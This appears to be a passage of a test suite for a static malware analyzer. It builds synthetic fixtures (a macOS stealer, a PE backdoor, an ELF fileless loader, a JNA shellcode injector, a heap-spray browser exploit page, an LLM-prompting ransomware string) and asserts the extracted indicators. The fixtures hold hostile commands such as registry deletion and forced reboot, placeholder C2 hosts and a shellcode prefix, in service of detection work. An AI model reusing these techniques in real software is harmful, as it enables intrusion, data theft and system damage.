    assert _decode_constant_value(0x08, struct.pack("<i", 20)) == 20
    assert _decode_constant_value(0x0D, struct.pack("<d", 10000.0)) == 10000.0
    assert _decode_constant_value(0x0E, "AES".encode("utf-16le")) == "AES"

    # Simulate ldc.i4.s 60; stsfld targetFPS; ldc.r8 10000.0
    fdef = {0x04000001: "Client.Program::targetFPS"}
    il = b"\x1f\x3c" + b"\x80" + struct.pack("<I", 0x04000001) + b"\x23" + struct.pack("<d", 10000.0)
    ev = _walk_il_events(il, None, {}, {}, fdef)
    assert ev == [("int", 60), ("stsfld", "Client.Program::targetFPS"), ("float", 10000.0)]


def test_macos_macho64_stealer_symtab_and_iocs() -> None:
    """Verify Mach-O64 static analyzer parses LC_SYMTAB offsets, browser/wallet paths, Telegram & recon."""
    # Build minimal synthetic Mach-O64 (x86_64) with LC_SYMTAB + cstrings
    strtab = b"\x00_SearchAndGrabChromium\x00_send_data_via_http\x00"
    cstrings = (
        b"\x00Google/Chrome/\x00Firefox/Profiles/\x00Coinomi/wallets/\x00Exodus/exodus.wallet/\x00"
        b"6N38VWS5BX.ru.keepcoder.Telegram\x00/Library/Keychains/login.keychain-db\x00"
        b"system_profiler SPHardwareDataType\x00198.51.100.42\x00"
    )
    symoff = 32 + 24
    nsyms = 2
    stroff = symoff + nsyms * 16
    hdr = struct.pack("<IIIIIIII", 0xFEEDFACF, 0x01000007, 3, 2, 1, 24, 0, 0)
    lc_symtab = struct.pack("<IIIIII", 0x2, 24, symoff, nsyms, stroff, len(strtab))
    sym1 = struct.pack("<IBBHQ", 1, 0x0F, 1, 0, 0x100022DF0)
    sym2 = struct.pack("<IBBHQ", 24, 0x0F, 1, 0, 0x100021DF0)
    macho = hdr + lc_symtab + sym1 + sym2 + strtab + cstrings

    rep = run_quickscan(macho, "demo_stealer", extract_children=False)
    assert rep["file_type"] == "Mach-O Executable (macOS)"
    assert rep["verdict"] == "malicious"
    mm = rep["static_metadata"]["macos_macho"]
    assert mm["notable_symbols"]["_SearchAndGrabChromium"] == "0x100022DF0"
    assert mm["notable_symbols"]["_send_data_via_http"] == "0x100021DF0"
    assert mm["targeted_browser_count"] == 2
    assert mm["targeted_wallet_count"] == 2
    assert mm["telegram_identifiers"] == ["6N38VWS5BX.ru.keepcoder.Telegram"]
    assert mm["recon_commands"] == ["system_profiler SPHardwareDataType"]
    assert mm["c2_ips"] == ["198.51.100.42"]

    from app.services.analyzers.macos_dmg_macho import _demangle_macho_cpp

    assert _demangle_macho_cpp("__Z11SendPayloadPhj") == "SendPayload"
    assert _demangle_macho_cpp("__Z6MsgCmdP11_TRANS_INFO") == "MsgCmd"
    assert _demangle_macho_cpp("_fopen") == "fopen"


def test_pe_native_backdoor_analyzer():
    import struct

    # Build minimal valid PE32 DLL with .text (RVA 0x1000) and .rdata (RVA 0x2000)
    ib = 0x10000000
    rdata_rva = 0x2000
    text_rva = 0x1000

    # Layout .rdata: IAT thunks at +0x00, Import Descriptors at +0x80, Hint/Name & DLL strings at +0x140, data strings at +0x300
    rdata = bytearray(0x600)
    dll_imports = [
        ("WS2_32.dll", ["socket", "htons", "gethostbyname", "send"]),
        ("KERNEL32.dll", ["TerminateProcess", "WriteFile", "MoveFileExA"]),
        ("SHELL32.dll", ["ShellExecuteA"]),
        ("MSVCRT.dll", ["_wtoi"]),
    ]

    iat_vas: dict[str, int] = {}
    thunk_off = 0x00
    desc_off = 0x80
    str_off = 0x140

    for dll_name, funcs in dll_imports:
        dll_rva = rdata_rva + str_off
        dll_b = dll_name.encode("ascii") + b"\x00"
        rdata[str_off : str_off + len(dll_b)] = dll_b
        str_off += len(dll_b)

        ft_rva = rdata_rva + thunk_off
        for fn in funcs:
            hn_rva = rdata_rva + str_off
            hn_b = b"\x00\x00" + fn.encode("ascii") + b"\x00"
            rdata[str_off : str_off + len(hn_b)] = hn_b
            str_off += len(hn_b)
            if str_off % 2:
                str_off += 1
            struct.pack_into("<I", rdata, thunk_off, hn_rva)
            iat_vas[fn] = ib + rdata_rva + thunk_off
            thunk_off += 4
        thunk_off += 4  # null terminator

        struct.pack_into("<IIIII", rdata, desc_off, ft_rva, 0, 0, dll_rva, ft_rva)
        desc_off += 20

    def _put_ascii(off: int, s: str) -> int:
        b = s.encode("ascii") + b"\x00"
        rdata[off : off + len(b)] = b
        return ib + rdata_rva + off

    def _put_utf16(off: int, s: str) -> int:
        b = s.encode("utf-16le") + b"\x00\x00"
        rdata[off : off + len(b)] = b
        return ib + rdata_rva + off

    va_port = _put_utf16(0x300, "8443")
    va_host = _put_ascii(0x320, "c2.demo.invalid")
    va_cmd = _put_ascii(0x340, "cmd.exe")
    va_reg = _put_ascii(0x350, "/c reg delete HKLM\\Software\\DemoSvc /f")
    va_dll = _put_ascii(0x390, "C:\\Windows\\demo_drop.dll")
    va_reboot = _put_ascii(0x3C0, "/c shutdown -r -t 0")

    # Assemble synthetic .text functions separated by `nop; nop`
    text = bytearray()
    t_va = ib + text_rva

    def _call_iat(name: str) -> bytes:
        return b"\xff\x15" + struct.pack("<I", iat_vas[name])

    def _push_imm32(v: int) -> bytes:
        return b"\x68" + struct.pack("<I", v)

    # Func 0 (0x10001000): XOR send routine (`xor bl, 5` loop + `send`)
    fn_send_va = t_va + len(text)
    text += b"\x31\xc0"  # xor eax, eax
    loop_top = len(text)
    text += b"\x80\xf3\x05"  # xor bl, 5
    text += b"\x40"  # inc eax
    text += b"\x3d\x00\x04\x00\x00"  # cmp eax, 0x400
    rel_jl = (loop_top - (len(text) + 2)) & 0xFF
    text += b"\x7c" + bytes([rel_jl])  # jl loop_top
    text += _call_iat("send") + b"\xc3\x90\x90"

    # Func 1: Winsock connect (`socket(2,1,6)`, `_wtoi("8443")`, `htons`, `gethostbyname`)
    text += b"\x6a\x06\x6a\x01\x6a\x02" + _call_iat("socket")
    text += _push_imm32(va_port) + _call_iat("_wtoi")
    text += b"\x50" + _call_iat("htons")
    text += _push_imm32(va_host) + _call_iat("gethostbyname")
    text += b"\xc3\x90\x90"

    # Func 2: TerminateProcess target
    fn_term_va = t_va + len(text)
    text += b"\x6a\x00\x6a\x01" + _call_iat("TerminateProcess") + b"\xc3\x90\x90"

    # Func 3: Shell reg delete + MoveFileExA
    text += _push_imm32(va_reg) + _push_imm32(va_cmd) + _call_iat("ShellExecuteA")
    text += b"\x6a\x04\x6a\x00" + _push_imm32(va_dll) + _call_iat("MoveFileExA")
    text += b"\xc3\x90\x90"

    # Func 4: Reboot routine
    fn_reboot_va = t_va + len(text)
    text += _push_imm32(va_reboot) + _push_imm32(va_cmd) + _call_iat("ShellExecuteA") + b"\xc3\x90\x90"

    # Func 5: Switch dispatcher (cases 1..2, case 2 calls fn_term_va)
    text += b"\x8d\x41\xff"  # lea eax, [ecx - 1]
    text += b"\x83\xf8\x01"  # cmp eax, 1
    text += b"\x77\x14"  # ja end
    jmp_tbl_patch = len(text) + 3
    text += b"\xff\x24\x85\x00\x00\x00\x00"  # jmp dword ptr [eax*4 + table_va]
    case1_va = t_va + len(text)
    text += b"\xc3"
    case2_va = t_va + len(text)
    call_rel = fn_term_va - (t_va + len(text) + 5)
    text += b"\xe8" + struct.pack("<i", call_rel) + b"\xc3"
    # Jump table at end of .text
    tbl_va = t_va + len(text)
    struct.pack_into("<I", text, jmp_tbl_patch, tbl_va)
    text += struct.pack("<II", case1_va, case2_va)

    text_padded = bytes(text).ljust(0x200, b"\x00")
    rdata_padded = bytes(rdata).ljust(0x600, b"\x00")

    # Assemble minimal PE32 headers (0x200 bytes)
    pe_off = 0x80
    hdr = bytearray(0x200)
    hdr[0:2] = b"MZ"
    struct.pack_into("<I", hdr, 0x3C, pe_off)
    hdr[pe_off : pe_off + 4] = b"PE\x00\x00"
    # COFF FileHeader: Machine=i386, NumberOfSections=2, SizeOfOptionalHeader=0xE0, Characteristics=DLL|EXEC
    struct.pack_into("<HHIIIHH", hdr, pe_off + 4, 0x014C, 2, 0, 0, 0, 0xE0, 0x2102)
    opt_off = pe_off + 24
    struct.pack_into("<HBBIIIIII", hdr, opt_off, 0x010B, 6, 0, 0x200, 0x600, 0, text_rva, text_rva, rdata_rva)
    struct.pack_into("<IIIHHHHHHIIIIHHIIIIII", hdr, opt_off + 28,
        ib, 0x1000, 0x200, 4, 0, 0, 0, 4, 0, 0, 0x3000, 0x200, 0, 2, 0, 0x10000, 0x1000, 0x10000, 0x1000, 0, 16)
    # DataDirectory[1] = Import Directory at rdata_rva + 0x80
    struct.pack_into("<II", hdr, opt_off + 96 + 8, rdata_rva + 0x80, 20 * (len(dll_imports) + 1))

    sec_off = opt_off + 0xE0
    struct.pack_into("<8sIIIIIIHHI", hdr, sec_off, b".text\x00\x00\x00", len(text), text_rva, len(text_padded), 0x200, 0, 0, 0, 0, 0x60000020)
    struct.pack_into("<8sIIIIIIHHI", hdr, sec_off + 40, b".rdata\x00\x00", len(rdata), rdata_rva, len(rdata_padded), 0x400, 0, 0, 0, 0, 0x40000040)

    pe_bytes = bytes(hdr) + text_padded + rdata_padded
    rep = run_quickscan(pe_bytes, "demo_backdoor.dll", extract_children=False)
    assert rep["verdict"] == "malicious"
    nb = rep["static_metadata"]["pe_native_backdoor"]
    assert nb["c2_ports"] == [8443]
    assert nb["socket_protocols"] == ["IPPROTO_TCP"]
    assert nb["c2_hosts"] == ["c2.demo.invalid"]
    assert nb["terminate_process_cases"] == [2]
    assert nb["network_send_xor_functions"][0]["function_va"] == hex(fn_send_va)
    assert nb["network_send_xor_functions"][0]["key"] == 5
    assert nb["deleted_registry_keys"] == ["HKLM\\Software\\DemoSvc"]
    assert nb["first_moved_filename"] == "demo_drop.dll"
    assert nb["system_reboot_functions"][0]["function_va"] == hex(fn_reboot_va)


def test_elf_memfd_loader_analyzer():
    import struct

    # Build minimal valid ELF64 x86-64 with .text, .plt, .rodata, .dynsym, .dynstr, .rela.plt, .shstrtab
    base_va = 0x400000
    text_va = base_va + 0x1000
    plt_va = base_va + 0x1400
    ro_va = base_va + 0x2000

    dyn_funcs = [
        "access",
        "gethostbyname",
        "connect",
        "sleep",
        "send",
        "syscall",
        "recv",
        "write",
        "setenv",
        "fexecve",
    ]
    # .dynstr & .dynsym & .rela.plt
    dynstr = bytearray(b"\x00")
    dynsym = bytearray(24)  # STN_UNDEF
    rela_plt = bytearray()
    plt_vas: dict[str, int] = {}

    for idx, fn in enumerate(dyn_funcs):
        name_off = len(dynstr)
        dynstr += fn.encode("ascii") + b"\x00"
        # Elf64_Sym: st_name, st_info=STB_GLOBAL|STT_FUNC(0x12), st_other, st_shndx, st_value, st_size
        dynsym += struct.pack("<IBBHQQ", name_off, 0x12, 0, 0, 0, 0)
        # Elf64_Rela: r_offset, r_info=(sym_idx<<32)|R_X86_64_JUMP_SLOT(7), r_addend
        rela_plt += struct.pack("<QQq", 0x601000 + idx * 8, ((idx + 1) << 32) | 7, 0)
        plt_vas[fn] = plt_va + 16 * (idx + 1)

    plt_bytes = b"\x90" * (16 * (len(dyn_funcs) + 1))

    # .rodata strings
    ro = bytearray(b"\x00")

    def _add_ro(s: str) -> int:
        va = ro_va + len(ro)
        ro.extend(s.encode("ascii") + b"\x00")
        return va

    va_guard = _add_ro("/tmp/demo_guard.lock")
    va_ip = _add_ro("198.51.100.77")
    va_hello = _add_ro("hi64  ")
    va_mfd = _add_ro("m")
    va_env = _add_ro("APPDIR")
    va_kwork = _add_ro("[kworker/1:0]")

    # Assemble synthetic x86-64 .text exercising the fileless loader pipeline
    code = bytearray()

    def _call(fn: str) -> bytes:
        rel = plt_vas[fn] - (text_va + len(code) + 5)
        return b"\xe8" + struct.pack("<i", rel)

    # access("/tmp/demo_guard.lock", 0)
    code += b"\xbf" + struct.pack("<I", va_guard)
    code += _call("access")
    # lea rdi, [rsp + 0x20]; mov esi, va_ip; rep movsb; mov word ptr [rsp + 0x1c], 2; mov word ptr [rsp + 0x1e], 0x901f (htons(8080))
    code += b"\x48\x8d\x7c\x24\x20" + b"\xbe" + struct.pack("<I", va_ip) + b"\xf3\xa4"
    code += b"\x66\xc7\x44\x24\x1c\x02\x00"
    code += b"\x66\xc7\x44\x24\x1e\x1f\x90"
    code += b"\x48\x8d\x7c\x24\x20"
    code += _call("gethostbyname")
    # connect() -> sleep(15)
    code += _call("connect")
    code += b"\xbf" + struct.pack("<I", 15)
    code += _call("sleep")
    # send(fd, "hi64  ", 6, 0)
    code += b"\xbe" + struct.pack("<I", va_hello)
    code += _call("send")
    # syscall(319, "m", 0)
    code += b"\xbe" + struct.pack("<I", va_mfd) + b"\xbf" + struct.pack("<I", 319)
    code += _call("syscall")
    # recv() -> xor byte ptr [rax], 0x5a loop -> write()
    code += _call("recv")
    loop_top = len(code)
    code += b"\x80\x30\x5a"  # xor byte ptr [rax], 0x5a
    code += b"\x48\xff\xc0"  # inc rax
    code += b"\x39\xce"  # cmp esi, ecx
    rel_jl = (loop_top - (len(code) + 2)) & 0xFF
    code += b"\x7c" + bytes([rel_jl])
    code += _call("write")
    # setenv("APPDIR", ..., 1)
    code += b"\xba\x01\x00\x00\x00" + b"\xbf" + struct.pack("<I", va_env)
    code += _call("setenv")
    # argva[0] = "[kworker/1:0]"; fexecve(fd, argva, env)
    code += b"\x48\x8d\x74\x24\x08"  # lea rsi, [rsp + 8]
    code += b"\x48\xc7\x44\x24\x08" + struct.pack("<I", va_kwork)  # mov qword ptr [rsp+8], va_kwork
    code += _call("fexecve")
    code += b"\xc3"

    # Build section header string table and assemble ELF64
    sections_spec = [
        (".text", 1, 6, text_va, bytes(code), 0, 0, 16, 0),
        (".plt", 1, 6, plt_va, plt_bytes, 0, 0, 16, 16),
        (".rodata", 1, 2, ro_va, bytes(ro), 0, 0, 8, 0),
        (".dynsym", 11, 2, 0, bytes(dynsym), 5, 1, 8, 24),
        (".dynstr", 3, 2, 0, bytes(dynstr), 0, 0, 1, 0),
        (".rela.plt", 4, 2, 0, bytes(rela_plt), 4, 2, 8, 24),
    ]
    shstrtab = bytearray(b"\x00")
    sec_name_offs = []
    for sp in sections_spec:
        sec_name_offs.append(len(shstrtab))
        shstrtab += sp[0].encode("ascii") + b"\x00"
    shstr_name_off = len(shstrtab)
    shstrtab += b".shstrtab\x00"

    body = bytearray(64)  # ELF64 header placeholder
    shdrs = [b"\x00" * 64]  # SHT_NULL
    for (nm, stype, flags, addr, content, link, info, align, entsize), noff in zip(sections_spec, sec_name_offs):
        while len(body) % 8:
            body.append(0)
        off = len(body)
        body += content
        shdrs.append(struct.pack("<IIQQQQIIQQ", noff, stype, flags, addr, off, len(content), link, info, align, entsize))

    while len(body) % 8:
        body.append(0)
    shstr_off = len(body)
    body += shstrtab
    shdrs.append(struct.pack("<IIQQQQIIQQ", shstr_name_off, 3, 0, 0, shstr_off, len(shstrtab), 0, 0, 1, 0))

    while len(body) % 8:
        body.append(0)
    shoff = len(body)
    for sh in shdrs:
        body += sh

    # Fill ELF64 header
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        b"\x7fELF\x02\x01\x01" + b"\x00" * 9,
        2,  # ET_EXEC
        62,  # EM_X86_64
        1,
        text_va,
        0,
        shoff,
        0,
        64,
        0,
        0,
        64,
        len(shdrs),
        len(shdrs) - 1,
    )
    body[0:64] = ehdr

    rep = run_quickscan(bytes(body), "demo_loader.elf", extract_children=False)
    assert rep["verdict"] == "malicious"
    ml = rep["static_metadata"]["elf_memfd_loader"]
    assert ml["c2_ips"] == ["198.51.100.77"]
    assert ml["c2_ports"] == [8080]
    assert ml["guard_file_paths"] == ["/tmp/demo_guard.lock"]
    assert ml["primary_syscall_number"] == 319
    assert ml["initial_send_strings"][0] == "hi64"
    assert ml["primary_xor_key_hex"] == "0x5a"
    assert ml["environment_variables"][0]["name"] == "APPDIR"
    assert ml["masqueraded_process_names"] == ["[kworker/1:0]"]
    assert ml["reconnect_sleep_seconds"] == 15


def test_java_jna_shellcode_injection_analyzer():
    import io
    import struct
    import zipfile

    # Build minimal synthetic JVM 52.0 classfile exercising JNA Native.loadLibrary, System.getProperty,
    # named ProcessArrayx64 string array, hex shellcode literal, and VirtualAllocEx/WriteProcessMemory/CreateRemoteThread.
    sc_hex = "fce8820000006089e531c0" + ("90" * 40)
    utf8s = [
        "demo/Injector",                                 # 1
        "java/lang/Object",                              # 2
        "Code",                                          # 3
        "run",                                           # 4
        "()V",                                           # 5
        "com/sun/jna/Native",                            # 6
        "loadLibrary",                                   # 7
        "(Ljava/lang/String;Ljava/lang/Class;)Ljava/lang/Object;",  # 8
        "kernel32",                                      # 9
        "java/lang/System",                              # 10
        "getProperty",                                   # 11
        "(Ljava/lang/String;)Ljava/lang/String;",        # 12
        "sun.arch.data.model",                           # 13
        "java/lang/String",                              # 14
        "C:\\Windows\\System32\\notepad.exe",            # 15
        "C:\\Windows\\System32\\calc.exe",               # 16
        "ProcessArrayx64",                               # 17
        "[Ljava/lang/String;",                           # 18
        sc_hex,                                          # 19
        "demo/IKernel32",                                # 20
        "VirtualAllocEx",                                # 21
        "WriteProcessMemory",                            # 22
        "CreateRemoteThread",                            # 23
    ]
    cp_entries = [b"\x01" + struct.pack(">H", len(s.encode())) + s.encode() for s in utf8s]
    # Add Class, String, NameAndType, Methodref, Fieldref entries (1-based after 23)
    # 24: Class(1) demo/Injector, 25: Class(2) Object, 26: Class(6) Native, 27: Class(10) System, 28: Class(14) String, 29: Class(20) IKernel32
    for ci in (1, 2, 6, 10, 14, 20):
        cp_entries.append(struct.pack(">BH", 7, ci))
    # 30..34: String refs for 9("kernel32"), 13("sun.arch.data.model"), 15(notepad), 16(calc), 19(sc_hex)
    for si in (9, 13, 15, 16, 19):
        cp_entries.append(struct.pack(">BH", 8, si))
    # 35..40: NameAndType: loadLibrary(7,8), getProperty(11,12), ProcessArrayx64(17,18), VirtualAllocEx(21,5), WriteProcessMemory(22,5), CreateRemoteThread(23,5)
    for ni, di in ((7, 8), (11, 12), (17, 18), (21, 5), (22, 5), (23, 5)):
        cp_entries.append(struct.pack(">BHH", 12, ni, di))
    # 41: Methodref(26,35) Native.loadLibrary, 42: Methodref(27,36) System.getProperty,
    # 43: Fieldref(24,37) ProcessArrayx64, 44..46: InterfaceMethodref(29,38..40)
    cp_entries.append(struct.pack(">BHH", 10, 26, 35))
    cp_entries.append(struct.pack(">BHH", 10, 27, 36))
    cp_entries.append(struct.pack(">BHH", 9, 24, 37))
    cp_entries.append(struct.pack(">BHH", 11, 29, 38))
    cp_entries.append(struct.pack(">BHH", 11, 29, 39))
    cp_entries.append(struct.pack(">BHH", 11, 29, 40))

    # Bytecode: ldc "kernel32"; invokestatic Native.loadLibrary; ldc "sun.arch.data.model"; invokestatic System.getProperty;
    # anewarray String; ldc notepad; aastore; ldc calc; aastore; putstatic ProcessArrayx64;
    # ldc sc_hex; invokeinterface VirtualAllocEx; WriteProcessMemory; CreateRemoteThread; return
    bc = (
        bytes([0x12, 30, 0xB8, 0, 41])
        + bytes([0x12, 31, 0xB8, 0, 42])
        + bytes([0xBD, 0, 28, 0x12, 32, 0x53, 0x12, 33, 0x53, 0xB3, 0, 43])
        + bytes([0x12, 34])
        + bytes([0xB9, 0, 44, 1, 0, 0xB9, 0, 45, 1, 0, 0xB9, 0, 46, 1, 0, 0xB1])
    )
    code_attr = struct.pack(">HHIHHI", 3, 12 + len(bc), 4, 4, len(bc), 0)[:0]  # build properly below
    code_body = struct.pack(">HHI", 4, 4, len(bc)) + bc + struct.pack(">HH", 0, 0)
    code_attr = struct.pack(">HI", 3, len(code_body)) + code_body

    cls_bytes = (
        struct.pack(">IHHH", 0xCAFEBABE, 0, 52, len(cp_entries) + 1)
        + b"".join(cp_entries)
        + struct.pack(">HHHH", 0x0021, 24, 25, 0)  # access, this, super, interfaces=0
        + struct.pack(">H", 0)  # fields=0
        + struct.pack(">H", 1)  # methods=1
        + struct.pack(">HHHH", 0x0009, 4, 5, 1)  # public static run()V, 1 attr
        + code_attr
        + struct.pack(">H", 0)  # class attrs=0
    )

    jbuf = io.BytesIO()
    with zipfile.ZipFile(jbuf, "w") as zf:
        zf.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: demo.Injector\n")
        zf.writestr("demo/Injector.class", cls_bytes)

    rep = run_quickscan(jbuf.getvalue(), "jna_loader.jar", extract_children=False)
    assert rep["verdict"] == "malicious"
    ni = rep["static_metadata"]["java_bytecode"]["native_injection"]
    assert ni["bridge_libraries"] == ["com.sun.jna.Native"]
    assert ni["system_properties"] == ["sun.arch.data.model"]
    assert ni["x64_target_process_count"] == 2
    assert ni["library_loads"][0]["api"] == "loadLibrary"
    assert ni["library_loads"][0]["library"] == "kernel32"
    assert ni["embedded_shellcodes"][0]["char_length"] == len(sc_hex)
    assert ni["memory_allocation_apis"] == ["VirtualAllocEx"]
    assert ni["memory_write_apis"] == ["WriteProcessMemory"]
    assert ni["execution_apis"] == ["CreateRemoteThread"]


def test_browser_exploit_html_analyzer():
    from urllib.parse import quote

    inner_js = (
        "function fmtHex(dw){var d=Number(dw)['toString'](16);return '%u'+d;}"
        "function sprayFn(){var s_arr=[];var arrLen=0x120;"
        "for(var i=0;i<arrLen;++i){s_arr[i]=document['createElement']('div');}"
        "document['write']('<embed src=demo1.swf />');}"
        "function trigUaf(){var s=document['getElementsByTagName']('script')[0];"
        "var c=document['createElement']('SELECT');s.onpropertychange=sprayFn;}"
    )
    enc = "".join(f"%{ord(ch):02x}" for ch in inner_js)
    html = (
        "<html><head><script>"
        "var encB36 = function(x){return x['toString'](36);};"
        f'var stageVar = "{enc}";'
        "</script><noscript><meta http-equiv='refresh' content='0;url=../fallback.php' /></noscript>"
        "</head></html>"
    ).encode("utf-8")

    rep = run_quickscan(html, "demo_exploit.html", extract_children=False)
    assert rep["verdict"] == "malicious"
    be = rep["static_metadata"]["browser_exploit_html"]
    assert be["base36_functions"] == ["encB36"]
    assert be["hex_formatter_functions"][0]["function"] == "fmtHex"
    assert be["hex_formatter_functions"][0]["container_var"] == "stageVar"
    assert be["dom_spray_arrays"][0]["array_name"] == "s_arr"
    assert be["dom_spray_arrays"][0]["length_decimal"] == 0x120
    assert be["noscript_redirects"][0]["endpoint"] == "fallback.php"
    assert be["uaf_trigger_functions"][0]["function"] == "trigUaf"
    assert be["embedded_swf_files"] == ["demo1.swf"]
    assert "CVE-2014-0322" in be["detected_cves"]


def test_dotnet_loader_il_call_arg_extractor():
    import struct
    from app.services.analyzers.dotnet_stealer_il import _extract_il_call_args

    class _FakeEntry:
        def __init__(self, value: str) -> None:
            self.value = value

    class _FakeUS:
        def __init__(self, mapping: dict[int, str]) -> None:
            self._m = mapping

        def get(self, idx: int) -> Any:
            return _FakeEntry(self._m[idx]) if idx in self._m else None

    us = _FakeUS({1: "\\DemoDir", 2: "https://example.invalid/stage.txt", 3: "\\drop.exe", 4: "\\state.txt"})
    mref = {
        0x0A000001: "CreateDirectory",
        0x0A000002: "UrlEncode",
        0x0A000003: "Sleep",
        0x0A000004: "Delete",
        0x0A000005: "Exists",
    }
    il = (
        b"\x72" + struct.pack("<I", 0x70000001) + b"\x28" + struct.pack("<I", 0x0A000001)
        + b"\x72" + struct.pack("<I", 0x70000002) + b"\x28" + struct.pack("<I", 0x0A000002)
        + b"\x20" + struct.pack("<i", 2500) + b"\x28" + struct.pack("<I", 0x0A000003)
        + b"\x72" + struct.pack("<I", 0x70000003) + b"\x28" + struct.pack("<I", 0x0A000004)
        + b"\x72" + struct.pack("<I", 0x70000004) + b"\x28" + struct.pack("<I", 0x0A000005)
    )
    events = _extract_il_call_args(il, us, {}, mref)
    by_callee = {e["callee"]: e for e in events}
    assert by_callee["CreateDirectory"]["recent_strs"] == ["\\DemoDir"]
    assert by_callee["UrlEncode"]["recent_strs"] == ["https://example.invalid/stage.txt"]
    assert by_callee["Sleep"]["last_int"] == 2500
    assert by_callee["Delete"]["recent_strs"] == ["\\drop.exe"]
    assert by_callee["Exists"]["recent_strs"] == ["\\state.txt"]


def test_pe_winhttp_x64_reg_arg_tracer():
    import capstone
    from app.services.analyzers.pe_winhttp_stager import _collect_x64_reg_args

    # lea rcx, [rip + 0x100]; mov r8d, 0x40; call qword ptr [rip + 0x200]
    code = (
        b"\x48\x8d\x0d\x00\x01\x00\x00"  # 0x140001000 (len 7) -> 0x140001107
        b"\x41\xb8\x40\x00\x00\x00"      # mov r8d, 0x40
        b"\xff\x15\x00\x02\x00\x00"      # call [rip+0x200]
    )
    md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64)
    insns = list(md.disasm(code, 0x140001000))
    args = _collect_x64_reg_args(insns, len(insns) - 1)
    assert args["rcx"] == (0x140001107, None)
    assert args["r8"] == (None, 0x40)


def test_go_ai_llm_ransomware_analyzer():
    from app.services.analyzers.go_pe_analyzer import _analyze_ai_llm_go_malware

    fake_rd = (
        b"http://172.42.0.253:11434/api/generate\x00"
        b"gpt-oss:20b\x00"
        b"You are a Lua code generator. "
        b"You are a Cybersecurity expert tasked with analyzing PII and cyberphysical systems. "
        b"Implement SPECK 128-bit ECB encryption in Lua reading target_file_list.log. "
        b"Include ransom note with Bitcoin address 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa.\x00"
    )
    iocs: dict[str, list[str]] = {"urls": [], "domains": [], "ips": []}
    ai = _analyze_ai_llm_go_malware(fake_rd, fake_rd, ["github.com/yuin/gopher-lua"], iocs)
    assert ai is not None
    assert ai["is_ai_ransomware"] is True
    assert ai["generated_script_languages"] == ["Lua"]
    assert "Cybersecurity expert" in ai["llm_assigned_roles"]
    assert ai["ai_models"] == ["gpt-oss:20b"]
    assert "172.42.0.253" in ai["llm_server_ips"]
    assert any("SPECK 128-bit" in a for a in ai["prompt_encryption_algorithms"])
    assert ai["btc_addresses"] == ["1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"]
    assert ai["target_file_lists"] == ["target_file_list.log"]


def test_go_macho_arm64_c2_agent():
    """Verify generic ARM64 Mach-O64 Go __gopclntab + register-ABI C2/persistence extraction."""
    import struct
    from app.services.analyzers.go_macho_analyzer import canonical_mime_header_key

    assert canonical_mime_header_key("x-custom-auth") == "X-Custom-Auth"

    # ARM64 instruction encoders
    def _movz(rd: int, imm16: int, shift: int = 0) -> bytes:
        hw = (shift // 16) & 3
        return struct.pack("<I", 0xD2800000 | (hw << 21) | ((imm16 & 0xFFFF) << 5) | (rd & 31))

    def _movk(rd: int, imm16: int, shift: int) -> bytes:
        hw = (shift // 16) & 3
        return struct.pack("<I", 0xF2800000 | (hw << 21) | ((imm16 & 0xFFFF) << 5) | (rd & 31))

    def _bl(pc: int, target: int) -> bytes:
        imm26 = ((target - pc) >> 2) & 0x03FFFFFF
        return struct.pack("<I", 0x94000000 | imm26)

    def _adrp(rd: int, pc: int, target_page: int) -> bytes:
        imm = ((target_page >> 12) - (pc >> 12)) & 0x1FFFFF
        immlo = imm & 3
        immhi = (imm >> 2) & 0x7FFFF
        return struct.pack("<I", 0x90000000 | (immlo << 29) | (immhi << 5) | (rd & 31))

    def _add_imm(rd: int, rn: int, imm12: int) -> bytes:
        return struct.pack("<I", 0x91000000 | ((imm12 & 0xFFF) << 10) | ((rn & 31) << 5) | (rd & 31))

    def _cmp_imm(rn: int, imm12: int) -> bytes:
        return struct.pack("<I", 0xF100001F | ((imm12 & 0xFFF) << 10) | ((rn & 31) << 5))

    def _b_cond(pc: int, target: int, cond: int) -> bytes:
        imm19 = ((target - pc) >> 2) & 0x7FFFF
        return struct.pack("<I", 0x54000000 | (imm19 << 5) | (cond & 0xF))

    _ret = struct.pack("<I", 0xD65F03C0)

    # Layout:
    # 0x100001000: __TEXT,__text
    # 0x100002000: __TEXT,__rodata
    # 0x100003000: __DATA_CONST,__gopclntab
    base = 0x100000000
    text_va = base + 0x1000
    ro_va = base + 0x2000
    pcln_va = base + 0x3000

    # Pooled .rodata strings (no NUL terminators between them — real Go style!)
    ro = bytearray()
    def _add_ro(s: bytes) -> tuple[int, int]:
        off = len(ro)
        ro.extend(s)
        return ro_va + off, len(s)

    p_hdr, l_hdr = _add_ro(b"x-custom-auth")
    p_sub, l_sub = _add_ro(b"msgpack")
    p_ws, l_ws = _add_ro(b"%s/api/v2/%s/ws")
    p_cfg, l_cfg = _add_ro(b"cfg/beacon.json")
    p_env, l_env = _add_ro(b"ACME_TLS_INSECURE_SKIP_VERIFY")
    p_lock, l_lock = _add_ro(b"acme-%s.lock")
    p_ioreg, l_ioreg = _add_ro(b"ioreg")
    p_cls, l_cls = _add_ro(b"IOPlatformExpertDevice")
    p_prop, l_prop = _add_ro(b"IOPlatformSerialNumber")
    plist_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<plist version="1.0"><dict>'
        b"<key>Label</key><string>com.acme.beacon</string>"
        b"<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>"
        b"</dict></plist>"
    )
    _add_ro(plist_xml)

    # Stubs at fixed offsets in __TEXT,__text
    stubs = [
        ("time.Sleep", 0x000),
        ("time.Until", 0x010),
        ("fmt.Sprintf", 0x020),
        ("net/textproto.CanonicalMIMEHeaderKey", 0x030),
        ("os.ReadFile", 0x040),
        ("os.Getenv", 0x050),
        ("runtime.convT64", 0x060),
        ("sync/atomic.(*Value).Store", 0x070),
        ("golang.org/x/sys/unix.Flock", 0x080),
        ("os/exec.Command", 0x090),
    ]
    stub_va = {name: text_va + off for name, off in stubs}
    text = bytearray(0x1000)
    for _, off in stubs:
        text[off : off + 4] = _ret

    def _emit_str(buf: bytearray, cur_pc: int, ptr_reg: int, len_reg: int, va: int, ln: int) -> int:
        buf += _adrp(ptr_reg, cur_pc, va & ~0xFFF)
        cur_pc += 4
        buf += _add_imm(ptr_reg, ptr_reg, va & 0xFFF)
        cur_pc += 4
